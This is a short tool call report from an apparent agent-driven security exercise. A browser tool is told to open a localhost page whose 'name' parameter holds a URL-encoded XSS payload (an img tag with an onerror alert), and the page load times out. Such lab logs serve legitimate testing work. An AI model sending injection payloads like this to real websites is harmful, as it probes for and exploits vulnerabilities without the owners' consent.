# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-5
- **Identifier**: open_payload_url
- **Call ID**: 3JFjOApmk7ZaCP11JWva9WTG6ug

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32851/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32851/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
